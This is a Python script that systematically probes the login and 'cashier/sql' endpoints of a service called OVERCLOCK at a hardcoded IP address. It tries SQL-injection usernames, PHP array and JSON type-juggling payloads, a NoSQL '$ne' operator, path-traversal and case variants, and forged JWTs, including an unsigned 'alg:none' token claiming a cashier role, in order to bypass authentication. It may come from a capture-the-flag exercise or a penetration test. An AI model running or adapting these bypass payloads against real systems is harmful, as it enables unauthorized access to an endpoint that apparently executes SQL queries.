#!/usr/bin/env python3
"""Systematic probe of OVERCLOCK auth boundary."""
import requests
import json
import sys

BASE = "http://54.151.159.120:8080"

def req(method, path, data=None, headers=None, use_json=True):
    url = BASE + path
    h = headers or {}
    if use_json and data is not None:
        h["Content-Type"] = "application/json"
        resp = requests.request(method, url, json=data, headers=h, allow_redirects=False, timeout=10)
    elif data is not None:
        resp = requests.request(method, url, data=data, headers=h, allow_redirects=False, timeout=10)
    else:
        resp = requests.request(method, url, headers=h, allow_redirects=False, timeout=10)
    return resp

# 1. Try PHP form submission with arrays - see if there's a different response
print("=== PHP LOGIN VARIANTS ===")
for username_val in ["admin", "admin'--", "\x00admin", " admin ", ""]:
    resp = req("POST", "/login", data={"username": username_val, "password": "x"}, use_json=False)
    # Check if response differs from baseline
    if "error-banner" in resp.text:
        if "display:flex" in resp.text or "Invalid" in resp.text or "invalid" in resp.text:
            print(f"  username={username_val!r}: DIFFERENT (error shown)")

# 2. Check PHP index.php POST behavior  
print("\n=== PHP INDEX.PHP VARIANTS ===")
for data in [
    {"username": "admin", "password": "x"},
    {"username[]": "admin", "password[]": "x"},
    {},
]:
    resp = req("POST", "/index.php", data=data, use_json=False)
    text = resp.text.strip()
    if text:
        print(f"  data={data}: status={resp.status_code}, body_preview={text[:200]}")

# 3. Try /api/v1/auth/login with JSON type juggling
print("\n=== GO LOGIN TYPE VARIANTS ===")
for body in [
    {"username": "", "password": ""},
    {"username": "admin", "password": True},
    {"username": "admin", "password": 0},
    {"username": "admin", "password": None},
    {"username": None, "password": "x"},
    {"username": True, "password": "x"},
    {"username": ["admin"], "password": "x"},
    {"username": {"$ne": None}, "password": "x"},  # NoSQL style
]:
    resp = req("POST", "/api/v1/auth/login", data=body)
    print(f"  {body}: {resp.status_code} {resp.text[:200]}")

# 4. Try auth bypass variations for cashier/sql
print("\n=== CASHIER/SQL AUTH BYPASS ===")
paths_to_try = [
    "/api/v1/cashier/sql",
    "/api/v1/CASHIER/sql",
    "/api/v1/cashier/SQL",
    "/api/v1/cashier/sql/",
    "/api/v1/cashier/sql?query=test",
    "/Api/V1/cashier/sql",
    "/api/v1/auth/../cashier/sql",
    "/api/v1/cashier/../cashier/sql",
    "//api/v1/cashier/sql",
]
for path in paths_to_try:
    resp = req("POST", path, data={"query": "SELECT 1"})
    print(f"  {path}: {resp.status_code} {resp.text[:200]}")

# 5. Try different auth header formats
print("\n=== AUTH HEADER VARIANTS for /cashier/sql ===")
for header_val in [
    "", 
    "Bearer ", 
    "Bearer null",
    "Bearer undefined",
    "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6IkNBU0hJRVIifQ.",
    "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImNhc2hpZXIiLCJyb2xlIjoiQ0FTSElFUiJ9.cashier",
    "bearer test",
]:
    resp = req("POST", "/api/v1/cashier/sql", 
               data={"query": "SELECT 1"},
               headers={"Authorization": header_val})
    result = resp.text[:200]
    if "unauthorized" not in result.lower() and "401" not in str(resp.status_code):
        print(f"  {header_val!r}: {resp.status_code} {result}")

print("\n=== DONE ===")
